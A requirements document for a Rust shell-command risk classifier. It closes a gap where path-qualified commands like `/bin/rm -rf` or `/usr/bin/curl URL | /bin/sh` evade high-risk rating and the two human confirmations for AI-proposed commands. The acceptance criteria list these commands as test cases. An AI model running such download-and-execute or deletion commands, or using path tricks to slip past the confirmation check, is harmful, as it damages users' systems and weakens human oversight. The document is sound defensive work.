# Classify path-qualified risky commands

## Goal

Ensure that invoking a known risky executable through an absolute or relative
path receives the same local risk classification as invoking it by bare command
name. This closes a confirmation-policy downgrade where commands such as
`/bin/rm -rf ...` or `/usr/bin/curl ... | /bin/sh` can currently be classified
as normal risk.

## Background

- `risk::classify` is the local authority for command risk. The model cannot
  lower its result.
- The classifier currently compares token text directly with names such as
  `rm`, `curl`, `sh`, and `git`.
- Path-qualified executable tokens therefore bypass those name matches even
  though the shell executes the same program.
- A false normal result changes an AI candidate from two confirmations to one,
  so this is a safety-policy defect rather than only a presentation issue.

## Requirements

- R1. At an executable position, compare a path-qualified token using its final
  non-empty path component while preserving the original token for all other
  risk checks.
- R2. Support absolute paths such as `/bin/rm` and relative paths such as
  `./rm` or `tools/rm` without filesystem access or path canonicalization.
- R3. Apply the behavior to every command segment, including commands after a
  pipeline operator, so `/usr/bin/curl URL | /bin/sh` is classified as high
  risk.
- R4. Preserve current classification for bare executable names.
- R5. Do not classify a path merely because its basename resembles a risky
  executable when the path is an ordinary argument, for example
  `printf '%s' /bin/rm`.
- R6. Keep the existing `RiskReason` identities, confirmation matrix, command
  validation, shell integration, and authorized-action protocol unchanged.
- R7. Add behavior-first unit tests through the public
  `risk::classify(&str) -> RiskAssessment` seam. Tests must not target a new
  private normalization helper directly.

## Acceptance Criteria

- [x] AC1. `/bin/rm -rf ./build` produces high risk with
  `FilesystemDeletion`.
- [x] AC2. `/usr/bin/curl https://example.test/x | /bin/sh` produces high risk
  with `RemotePipeToInterpreter`.
- [x] AC3. A path-qualified Git destructive command, such as
  `/usr/bin/git reset --hard HEAD~1`, remains high risk with the existing Git
  reason identities.
- [x] AC4. Relative path-qualified risky executables receive the same risk
  level as their bare-name equivalents.
- [x] AC5. `printf '%s' /bin/rm` remains normal risk, proving normalization is
  limited to executable positions.
- [x] AC6. Existing bare-name risk tests continue to pass.
- [ ] AC7. Formatting, Clippy with warnings denied, the complete test suite,
  and `git diff --check` pass under the project-pinned Rust toolchain.

## Out of Scope

- Expanding the risky-command catalog.
- Changing risk levels, risk reason wording, or confirmation counts.
- Refactoring the complete lexer or rule engine.
- Resolving aliases, symlinks, shell functions, or executable contents through
  filesystem inspection.
- PATH collection, credential redaction, licensing, and rule modularization
  work identified during the repository review.

## Technical Constraints

- This is a lightweight task and remains PRD-only.
- The implementation must be deterministic and purely lexical.
- The first TDD slice covers a path-qualified deletion command. The second
  covers a path-qualified remote-download pipeline while preserving a benign
  path argument.
